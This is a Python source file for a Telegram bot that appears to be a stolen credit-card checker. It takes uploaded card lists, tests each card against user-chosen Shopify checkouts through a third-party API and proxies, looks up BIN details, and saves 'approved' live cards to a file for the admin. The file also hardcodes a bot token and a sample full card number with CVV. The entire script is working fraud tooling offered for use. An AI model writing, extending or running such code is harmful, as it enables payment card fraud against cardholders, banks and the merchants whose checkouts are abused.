import requests
import telebot
import time
from telebot import types
import os
import random
import re
import json
import base64
from bs4 import BeautifulSoup
from requests.adapters import HTTPAdapter
from urllib3.util.retry import Retry

# Telegram bot token
token = '8317119228:AAG4kzBWnBoEXHsrMFxNBsW0y8f5_hGzBpQ'
bot = telebot.TeleBot(token, parse_mode="HTML")

# Admin ID
admin_id = '6775748231'

# File to store subscribers
SUBSCRIBERS_FILE = 'subscribers.json'

# File to store user-specific site URLs
SITE_FILE = 'site.json'

# File to store URLs with prices
SITE_TXT_FILE = 'site.txt'

# File to store user proxies
PROXY_FILE = 'proxies.json'

# List of authorized subscriber IDs
subscribers = []

# Dictionary to store user-specific sites {chat_id: site_url}
user_sites = {}

# Dictionary to store user proxies {chat_id: proxy}
user_proxies = {}

# 3DS CC preference (None until user selects Yes/No)
want_3ds = None

# Helper function to format price as $X.XX
def format_price(price):
    try:
        # Convert to float and format with two decimal places
        return f"${float(price):.2f}"
    except (ValueError, TypeError):
        return "$0.00"

# Load subscribers from JSON file
def load_subscribers():
    global subscribers
    try:
        if os.path.exists(SUBSCRIBERS_FILE):
            with open(SUBSCRIBERS_FILE, 'r') as f:
                subscribers = json.load(f)
        else:
            subscribers = ['6775748231']
            save_subscribers()
    except Exception as e:
        print(f"Error loading subscribers: {e}")
        subscribers = ['6775748231']
        save_subscribers()

# Save subscribers to JSON file
def save_subscribers():
    try:
        with open(SUBSCRIBERS_FILE, 'w') as f:
            json.dump(subscribers, f)
    except Exception as e:
        print(f"Error saving subscribers: {e}")

# Load user-specific sites from JSON file
def load_site():
    global user_sites
    try:
        if os.path.exists(SITE_FILE):
            with open(SITE_FILE, 'r') as f:
                user_sites = json.load(f)
        else:
            user_sites = {}
            save_site()
    except Exception as e:
        print(f"Error loading sites: {e}")
        user_sites = {}
        save_site()

# Save user-specific sites to JSON file
def save_site():
    try:
        with open(SITE_FILE, 'w') as f:
            json.dump(user_sites, f)
        return True
    except Exception as e:
        print(f"Error saving sites: {e}")
        return False

# Load user proxies from JSON file
def load_proxies():
    global user_proxies
    try:
        if os.path.exists(PROXY_FILE):
            with open(PROXY_FILE, 'r') as f:
                user_proxies = json.load(f)
        else:
            user_proxies = {}
            save_proxies()
    except Exception as e:
        print(f"Error loading proxies: {e}")
        user_proxies = {}
        save_proxies()

# Save user proxies to JSON file
def save_proxies():
    try:
        with open(PROXY_FILE, 'w') as f:
            json.dump(user_proxies, f)
        return True
    except Exception as e:
        print(f"Error saving proxies: {e}")
        return False

# Save URL and price to site.txt
def save_url_price(url, price):
    try:
        formatted_price = format_price(price)
        with open(SITE_TXT_FILE, 'a', encoding='utf-8') as f:
            f.write(f"{url} {formatted_price}\n")
        return True
    except Exception as e:
        print(f"Error saving URL to site.txt: {e}")
        return False

# Initialize subscribers, sites and proxies
load_subscribers()
load_site()
load_proxies()

# Function to check card using new API with proxy support
def check_card_api(fullcc, site=None, proxy=None):
    session = requests.Session()
    retries = Retry(total=2, backoff_factor=1, status_forcelist=[429, 500, 502, 503, 504])
    session.mount('https://', HTTPAdapter(max_retries=retries))
    
    # Set proxy if provided
    proxies = None
    if proxy:
        try:
            # Handle different proxy formats
            if '@' in proxy:
                # Format: username:password@host:port
                proxies = {
                    'http': f'http://{proxy}',
                    'https': f'http://{proxy}'
                }
            else:
                # Format: host:port or ip:port
                proxies = {
                    'http': f'http://{proxy}',
                    'https': f'http://{proxy}'
                }
        except Exception as e:
            return {
                "status": "Decline ❌",
                "response": f"Proxy Error: {str(e)}",
                "price": "N/A",
                "gateway": "Unknown",
                "cc": fullcc,
                "time_taken": 0
            }
    
    try:
        cc_num, mm, yy, cvc = fullcc.split("|")
        # New API endpoint
        url = f"https://autosh.arpitchk.shop/puto.php/?site={site}&cc={fullcc}"
        start_time = time.time()
        response = session.get(url, timeout=10, proxies=proxies)
        response.raise_for_status()
        data = response.json()
        time_taken = time.time() - start_time
        
        # Parse response from new API
        if data.get("status") == "Approved" or data.get("result") == "Approved" or "approved" in str(data).lower():
            return {
                "status": "Approved ✅",
                "response": data.get("message", "Approved"),
                "price": data.get("price", "N/A"),
                "gateway": data.get("gateway", "Auto Shopify"),
                "cc": data.get("cc", fullcc),
                "time_taken": time_taken
            }
        else:
            return {
                "status": "Decline ❌",
                "response": data.get("message", "Declined"),
                "price": data.get("price", "N/A"),
                "gateway": data.get("gateway", "Unknown"),
                "cc": fullcc,
                "time_taken": time_taken
            }
    except requests.exceptions.Timeout:
        return {
            "status": "Decline ❌",
            "response": "API Timeout",
            "price": "N/A",
            "gateway": "Unknown",
            "cc": fullcc,
            "time_taken": 0
        }
    except requests.RequestException as e:
        return {
            "status": "Decline ❌",
            "response": f"API Error: {str(e)}",
            "price": "N/A",
            "gateway": "Unknown",
            "cc": fullcc,
            "time_taken": 0
        }
    except (ValueError, KeyError):
        return {
            "status": "Decline ❌",
            "response": "Invalid API response",
            "price": "N/A",
            "gateway": "Unknown",
            "cc": fullcc,
            "time_taken": 0
        }

@bot.message_handler(commands=["start"])
def start(message):
    if str(message.chat.id) not in subscribers:
        bot.reply_to(message, "Only for authorized users 🙄💗")
        return
    bot.reply_to(message, "Send the file now")

@bot.message_handler(commands=["myurl", ".myurl"])
def set_site(message):
    if str(message.chat.id) not in subscribers:
        bot.reply_to(message, "Only for authorized users 🙄💗")
        return
    try:
        url = message.text.split(maxsplit=1)[1].strip()
        if not url.startswith(('http://', 'https://')):
            url = 'https://' + url
        # Relaxed URL validation
        if not re.match(r'^https?://[\w\-\.]+/?$', url):
            bot.reply_to(message, "Invalid URL format. Please provide a valid URL (e.g., https://shop.example.com).")
            return
        
        # Send temporary message
        temp_msg = bot.reply_to(message, "Checking your site...⌛")
        
        # Store site for this user
        chat_id = str(message.chat.id)
        user_sites[chat_id] = url
        if not save_site():
            bot.edit_message_text("Failed to save site URL. Please try again.", 
                               chat_id=message.chat.id, 
                               message_id=temp_msg.message_id)
            return
        
        # Test with a sample card
        test_cc = "4504400045685018|04|28|380"
        # Get user proxy if exists
        proxy = user_proxies.get(chat_id)
        api_result = check_card_api(test_cc, site=url, proxy=proxy)
        
        # Format gateway with formatted price
        gateway = f"Auto Shopify {format_price(api_result['price'])}"
        
        # Save URL and price to site.txt
        save_url_price(url, api_result['price'])
        
        proxy_status = "With Proxy ✅" if proxy else "Without Proxy"
        response_msg = f"""OxEnv | Site Added ✅
[ϟ] Site: {url}
[ϟ] Gateway: {gateway}
[ϟ] Proxy: {proxy_status}
[ϟ] Time Taken: {api_result['time_taken']:.1f}s
━━━━━━━━━━━━━"""
        bot.edit_message_text(response_msg, 
                           chat_id=message.chat.id, 
                           message_id=temp_msg.message_id)
    except IndexError:
        bot.reply_to(message, "Please provide a URL. Usage: /myurl url or .myurl url")
    except Exception as e:
        bot.edit_message_text(f"Error processing site: {str(e)}", 
                           chat_id=message.chat.id, 
                           message_id=temp_msg.message_id if 'temp_msg' in locals() else None)

@bot.message_handler(commands=["addproxy"])
def add_proxy(message):
    if str(message.chat.id) not in subscribers:
        bot.reply_to(message, "Only for authorized users 🙄💗")
        return
    try:
        proxy = message.text.split(maxsplit=1)[1].strip()
        chat_id = str(message.chat.id)
        
        # Send temporary message
        temp_msg = bot.reply_to(message, "Testing your proxy...⌛")
        
        # Test proxy with a sample request
        try:
            session = requests.Session()
            proxies = {
                'http': f'http://{proxy}',
                'https': f'http://{proxy}'
            }
            
            # Test the proxy with shorter timeout
            test_response = session.get('https://httpbin.org/ip', timeout=8, proxies=proxies)
            if test_response.status_code == 200:
                # Proxy is working, save it
                user_proxies[chat_id] = proxy
                if save_proxies():
                    # Test with site if available
                    site = user_sites.get(chat_id)
                    if site:
                        test_cc = "4504400045685018|04|28|380"
                        api_result = check_card_api(test_cc, site=site, proxy=proxy)
                        
                        response_msg = f"""Proxy Added Successfully ✅
[ϟ] Proxy: {proxy}
[ϟ] Status: Working ✅
[ϟ] Site Test: {api_result['status']}
[ϟ] Response: {api_result['response']}
━━━━━━━━━━━━━"""
                    else:
                        response_msg = f"""Proxy Added Successfully ✅
[ϟ] Proxy: {proxy}
[ϟ] Status: Working ✅
[ℹ] Set a site using /myurl to test cards
━━━━━━━━━━━━━"""
                else:
                    response_msg = "Failed to save proxy. Please try again."
            else:
                response_msg = f"Proxy test failed. Status code: {test_response.status_code}"
                
        except requests.exceptions.Timeout:
            response_msg = "Proxy test failed: Timeout - Proxy is too slow or not responding"
        except Exception as e:
            response_msg = f"Proxy test failed: {str(e)}"
        
        bot.edit_message_text(response_msg, 
                           chat_id=message.chat.id, 
                           message_id=temp_msg.message_id)
        
    except IndexError:
        bot.reply_to(message, "Please provide a proxy. Usage: /addproxy proxy_url")
    except Exception as e:
        bot.edit_message_text(f"Error processing proxy: {str(e)}", 
                           chat_id=message.chat.id, 
                           message_id=temp_msg.message_id if 'temp_msg' in locals() else None)

@bot.message_handler(commands=["removeproxy"])
def remove_proxy(message):
    if str(message.chat.id) not in subscribers:
        bot.reply_to(message, "Only for authorized users 🙄💗")
        return
    chat_id = str(message.chat.id)
    if chat_id in user_proxies:
        del user_proxies[chat_id]
        if save_proxies():
            bot.reply_to(message, "Proxy removed successfully ✅")
        else:
            bot.reply_to(message, "Failed to remove proxy. Please try again.")
    else:
        bot.reply_to(message, "No proxy found for your account.")

@bot.message_handler(commands=["myproxy"])
def show_proxy(message):
    if str(message.chat.id) not in subscribers:
        bot.reply_to(message, "Only for authorized users 🙄💗")
        return
    chat_id = str(message.chat.id)
    proxy = user_proxies.get(chat_id)
    if proxy:
        bot.reply_to(message, f"Your current proxy:\n`{proxy}`", parse_mode="Markdown")
    else:
        bot.reply_to(message, "No proxy set for your account. Use /addproxy to add one.")

@bot.message_handler(commands=["adduser"])
def add_user(message):
    if str(message.chat.id) != admin_id:
        bot.reply_to(message, "You are not authorized to use this command!")
        return
    try:
        user_id = message.text.split()[1]
        if not user_id.isdigit():
            bot.reply_to(message, "Invalid user ID. Please provide a numeric Telegram user ID.")
            return
        if user_id in subscribers:
            bot.reply_to(message, f"User {user_id} is already authorized.")
            return
        subscribers.append(user_id)
        save_subscribers()
        bot.reply_to(message, f"User {user_id} has been added to authorized users.")
    except IndexError:
        bot.reply_to(message, "Please provide a user ID. Usage: /adduser <code>user_id</code>")

@bot.message_handler(commands=["removeuser"])
def remove_user(message):
    if str(message.chat.id) != admin_id:
        bot.reply_to(message, "You are not authorized to use this command!")
        return
    try:
        user_id = message.text.split()[1]
        if not user_id.isdigit():
            bot.reply_to(message, "Invalid user ID. Please provide a numeric Telegram user ID.")
            return
        if user_id not in subscribers:
            bot.reply_to(message, f"User {user_id} is not in the authorized list.")
            return
        subscribers.remove(user_id)
        save_subscribers()
        bot.reply_to(message, f"User {user_id} has been removed from authorized users.")
    except IndexError:
        bot.reply_to(message, "Please provide a user ID. Usage: /removeuser <code>user_id</code>")

@bot.message_handler(commands=["listusers"])
def list_users(message):
    if str(message.chat.id) != admin_id:
        bot.reply_to(message, "You are not authorized to use this command!")
        return
    if not subscribers:
        bot.reply_to(message, "No authorized users found.")
        return
    users_list = "\n".join(subscribers)
    bot.reply_to(message, f"Authorized Users:\n{users_list}")

@bot.message_handler(commands=["getfile"])
def get_file(message):
    if str(message.chat.id) != admin_id:
        bot.reply_to(message, "You are not authorized to use this command!")
        return
    if not os.path.exists("approved.txt"):
        bot.reply_to(message, "No approved cards file found.")
        return
    try:
        with open("approved.txt", "rb") as f:
            bot.send_document(message.chat.id, f, caption="Approved Cards")
    except Exception as e:
        bot.reply_to(message, f"Error sending file: {e}")

def get_bin_info(bin_number):
    session = requests.Session()
    retries = Retry(total=2, backoff_factor=1, status_forcelist=[429, 500, 502, 503, 504])
    session.mount('https://', HTTPAdapter(max_retries=retries))
    
    try:
        req = session.get(f"https://bins.antipublic.cc/bins/{bin_number}", timeout=8)
        req.raise_for_status()
        return {
            "brand": req.json().get("brand", "Unknown"),
            "card_type": req.json().get("type", "Unknown"),
            "level": req.json().get("level", "Unknown"),
            "bank": req.json().get("bank", "Unknown"),
            "country_name": req.json().get("country_name", "Unknown"),
            "country_flag": req.json().get("country_flag", ""),
        }
    except Exception:
        return {
            "brand": "Unknown",
            "card_type": "Unknown",
            "level": "Unknown",
            "bank": "Unknown",
            "country_name": "Unknown",
            "country_flag": "",
        }

def save_approved_cc(fullcc, bin_info, reason):
    try:
        with open("approved.txt", "a", encoding="utf-8") as f:
            f.write(f"{fullcc}\n")
    except Exception as e:
        print(f"Error saving approved CC: {e}")

@bot.message_handler(content_types=["document"])
def main(message):
    if str(message.chat.id) not in subscribers:
        bot.reply_to(message, "Only for authorized users 🙄💗")
        return
    
    chat_id = str(message.chat.id)
    if chat_id not in user_sites or not user_sites[chat_id]:
        bot.reply_to(message, "No site URL set. Please set a site using /myurl url or .myurl url.")
        return
    
    global want_3ds
    want_3ds = None
    
    # Send 3DS CC prompt with inline buttons
    markup = types.InlineKeyboardMarkup(row_width=2)
    yes_button = types.InlineKeyboardButton("Yes ✅", callback_data=f"3ds_yes_{message.message_id}")
    no_button = types.InlineKeyboardButton("No ❌", callback_data=f"3ds_no_{message.message_id}")
    markup.add(yes_button, no_button)
    
    # Check if user has proxy
    proxy_status = "With Proxy ✅" if user_proxies.get(chat_id) else "Without Proxy"
    bot.reply_to(message, f"Are you need for 3ds ccs in chat?\nProxy Status: {proxy_status}", reply_markup=markup)
    
    # Store message and file details for callback
    try:
        with open("temp_file.txt", "wb") as w:
            file_info = bot.get_file(message.document.file_id)
            ee = bot.download_file(file_info.file_path)
            w.write(ee)
    except Exception as e:
        bot.reply_to(message, f"Error downloading file: {e}")
        return

@bot.callback_query_handler(func=lambda call: call.data.startswith("3ds_"))
def handle_3ds_choice(call):
    global want_3ds
    message_id = int(call.data.split("_")[-1])
    
    if call.data.startswith("3ds_yes"):
        want_3ds = True
    elif call.data.startswith("3ds_no"):
        want_3ds = False
    
    # Delete the prompt message
    try:
        bot.delete_message(call.message.chat.id, call.message.message_id)
    except Exception as e:
        print(f"Error deleting prompt message: {e}")
    
    # Get user-specific site and proxy
    chat_id = str(call.message.chat.id)
    if chat_id not in user_sites or not user_sites[chat_id]:
        bot.send_message(call.message.chat.id, "No site URL set. Please set a site using /myurl url or .myurl url.")
        return
    
    user_site = user_sites[chat_id]
    user_proxy = user_proxies.get(chat_id)
    
    # Proceed with card checking
    dd = 0
    live = 0
    ko = bot.send_message(call.message.chat.id, "Checking Your Cards...⌛").message_id
    
    try:
        with open("temp_file.txt", 'r') as file:
            lino = file.readlines()
            cleaned_lino = []
            for line in lino:
                parts = line.strip().split("|")
                if len(parts) == 4:
                    parts[0] = re.sub(r'[^0-9]', '', parts[0])
                    cleaned_lino.append("|".join(parts))
            total = len(cleaned_lino)
            for cc in cleaned_lino:
                cc = cc.strip()
                if not cc:
                    continue
                
                current_dir = os.getcwd()
                for filename in os.listdir(current_dir):
                    if filename.endswith(".stop"):
                        bot.edit_message_text(chat_id=call.message.chat.id, message_id=ko, text='𝗦𝗧𝗢𝗣𝗣𝗘𝗗 ✅\n𝗕𝗢𝗧 𝗕𝗬 ➜ @CODExHYPER')
                        try:
                            os.remove('stop.stop')
                        except:
                            pass
                        return
                
                try:
                    cc_num, mm, yy, cvc = cc.split("|")
                    cc_num = re.sub(r'[^0-9]', '', cc_num)  # Fixed regex
                    if cc_num.startswith('34') or cc_num.startswith('37'):
                        valid_length = 15
                    elif cc_num.startswith('30') or cc_num.startswith('36') or cc_num.startswith('38'):
                        valid_length = 14
                    else:
                        valid_length = range(12, 20)
                    if (isinstance(valid_length, int) and len(cc_num) != valid_length) or \
                       (isinstance(valid_length, range) and len(cc_num) not in valid_length):
                        dd += 1
                        last = f"Decline ❌ - Invalid card number length ({len(cc_num)} digits)"
                        continue
                except ValueError:
                    dd += 1
                    last = "Decline ❌ - Invalid Format"
                    continue
                
                fullcc = f"{cc_num}|{mm}|{yy}|{cvc}"
                bin_number = cc_num[:6]
                bin_info = get_bin_info(bin_number)
                
                # Check card using user's specific site and proxy
                api_result = check_card_api(fullcc, site=user_site, proxy=user_proxy)
                reason = api_result["response"]
                price = format_price(api_result["price"])
                gateway = api_result["gateway"]
                
                # Determine approval based on want_3ds
                if want_3ds:
                    # Yes: Only 3DS CCs are approved, but not saved
                    if "3ds" in reason.lower():
                        status = "Approved ✅"
                        live += 1
                        last = f"Approved ✅ - {reason}"
                    else:
                        status = "Decline ❌"
                        dd += 1
                        last = f"Decline ❌ - {reason}"
                else:
                    # No: 3DS CCs are declined, others follow API status
                    if "3ds" in reason.lower():
                        status = "Decline ❌"
                        dd += 1
                        last = f"Decline ❌ - {reason}"
                    else:
                        # Assume non-3DS cards can be approved based on API
                        status = api_result["status"]
                        if status == "Approved ✅":
                            live += 1
                            save_approved_cc(fullcc, bin_info, reason)
                            last = f"Approved ✅ - {reason}"
                        else:
                            dd += 1
                            last = f"Decline ❌ - {reason}"
                
                reason_only = last.split(" - ", 1)[1] if " - " in last else last
                
                mes = types.InlineKeyboardMarkup(row_width=1)
                cm1 = types.InlineKeyboardButton(f"• {fullcc} •", callback_data='u8')
                status_btn = types.InlineKeyboardButton(f"• 𝗦𝗧𝗔𝗧𝗨𝗦 ➜ {reason_only} •", callback_data='u8')
                cm3 = types.InlineKeyboardButton(f"• 𝗔𝗣𝗣𝗥𝗢𝗩𝗘𝗗 ✅ ➜ [ {live} ] •", callback_data='x')
                cm4 = types.InlineKeyboardButton(f"• 𝗗𝗘𝗖𝗟𝗜𝗡𝗘𝗗 ❌ ➜ [ {dd} ] •", callback_data='x')
                cm5 = types.InlineKeyboardButton(f"• 𝗧𝗢𝗧𝗔𝗟 👻 ➜ [ {total} ] •", callback_data='x')
                stop = types.InlineKeyboardButton(f"[ 𝐒𝐓𝐎𝐏 ]", callback_data='stop')
                mes.add(cm1, status_btn, cm3, cm4, cm5, stop)
                bot.edit_message_text(chat_id=call.message.chat.id, message_id=ko, text='''Wait for processing 
𝒃𝒚 ➜ @CODExHYPER ''', reply_markup=mes)
                
                if status == "Approved ✅":
                    proxy_status = "With Proxy ✅" if user_proxy else "Without Proxy"
                    msg = f'''◆ 𝑪𝑨𝑹𝑫  ➜ <code>{fullcc}</code> 
◆ 𝑺𝑻𝑨𝑻𝑼𝑺 ➜ 𝘼𝙋𝙋𝙍𝙊𝙑𝙀𝘿 ✅
◆ 𝑹𝑬𝑺𝑼𝑳𝑻 ➜ {reason}
◆ 𝑷𝑹𝑰𝑪𝑬 ➜ {price}
◆ 𝑮𝑨𝑻𝑬𝑾𝑨𝒀 ➜ {gateway}
◆ 𝑷𝑹𝑶𝑿𝒀 ➜ {proxy_status}
━━━━━━━━━━━━━━━━━
◆ 𝑩𝑰𝑵 ➜ {bin_number} - {bin_info['brand']} - {bin_info['card_type']}
◆ 𝑪𝑶𝑼𝑵𝑻𝑹𝒀 ➜ {bin_info['country_name']} - {bin_info['country_flag']}
◆ 𝑩𝑨𝑵𝑲 ➜ {bin_info['bank']}
━━━━━━━━━━━━━━━━━
◆ 𝑩𝒀: @CODExHYPER'''
                    bot.send_message(call.message.chat.id, msg)
                
                time.sleep(0.5)  # Reduced sleep time
                
    except Exception as e:
        bot.edit_message_text(chat_id=call.message.chat.id, message_id=ko, text=f"Error processing file: {e}")
    
    # Clean up temporary file and reset 3DS preference
    try:
        os.remove("temp_file.txt")
    except Exception:
        pass
    want_3ds = None
    bot.edit_message_text(chat_id=call.message.chat.id, message_id=ko, text='𝗕𝗘𝗘𝗡 𝗖𝗢𝗠𝗣𝗟𝗘𝗧𝗘𝗗 ✅\n𝗕𝗢𝗧 𝗕𝗬 ➜ @CODExHYPER')

@bot.callback_query_handler(func=lambda call: call.data == 'stop')
def menu_callback(call):
    try:
        with open("stop.stop", "w") as file:
            pass
    except Exception as e:
        print(f"Error creating stop file: {e}")

# Improved polling with error handling
def start_bot():
    while True:
        try:
            print("Bot started successfully!")
            bot.polling(none_stop=True, timeout=30)  # Increased timeout
        except Exception as e:
            print(f"Bot crashed with error: {e}")
            print("Restarting bot in 5 seconds...")
            time.sleep(5)

if __name__ == "__main__":
    print("+--------------------------------------------------------+")
    start_bot()